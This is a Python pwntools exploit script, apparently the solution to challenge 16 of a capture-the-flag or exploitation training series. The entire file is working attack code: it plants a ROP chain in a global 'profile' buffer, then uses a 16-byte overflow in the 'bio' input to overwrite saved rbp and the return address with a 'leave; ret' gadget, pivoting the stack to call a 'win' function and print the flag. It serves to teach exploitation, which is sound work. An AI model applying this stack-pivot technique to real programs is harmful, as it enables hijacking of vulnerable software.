"""16 Stack pivot: put a small ROP chain in the global profile buffer, then use the 16-byte overflow to
set saved rbp = fake stack and return into `leave; ret`, which moves rsp onto our chain."""
from common import start, step, show, done, find_flag, protections
from pwn import p64, ROP

elf, io = start("16")
show("protections", protections(elf))
rop = ROP(elf)
leave_ret = rop.find_gadget(["leave", "ret"])[0]
ret = rop.find_gadget(["ret"])[0]
fake = elf.symbols["profile"] + 0xf00          # leave room below for the stack frames of win/printf
show("profile (global)", hex(elf.symbols["profile"]))
show("leave; ret", hex(leave_ret))
step("profile at fake: [new rbp][ret][win]  (leave: rsp = rbp; pop rbp; then ret pops our chain)")
chain = p64(0) + p64(ret) + p64(elf.symbols["win"])
io.sendafter(b"Profile: ", (b"P" * 0xf00 + chain).ljust(0x1000, b"\x00"))
step("Bio overflow: 0x20 bytes + saved rbp = fake + return = leave; ret")
io.sendafter(b"bio: ", b"A" * 0x20 + p64(fake) + p64(leave_ret))
out = io.recvall(timeout=3)
show("output", out)
done(find_flag(out))
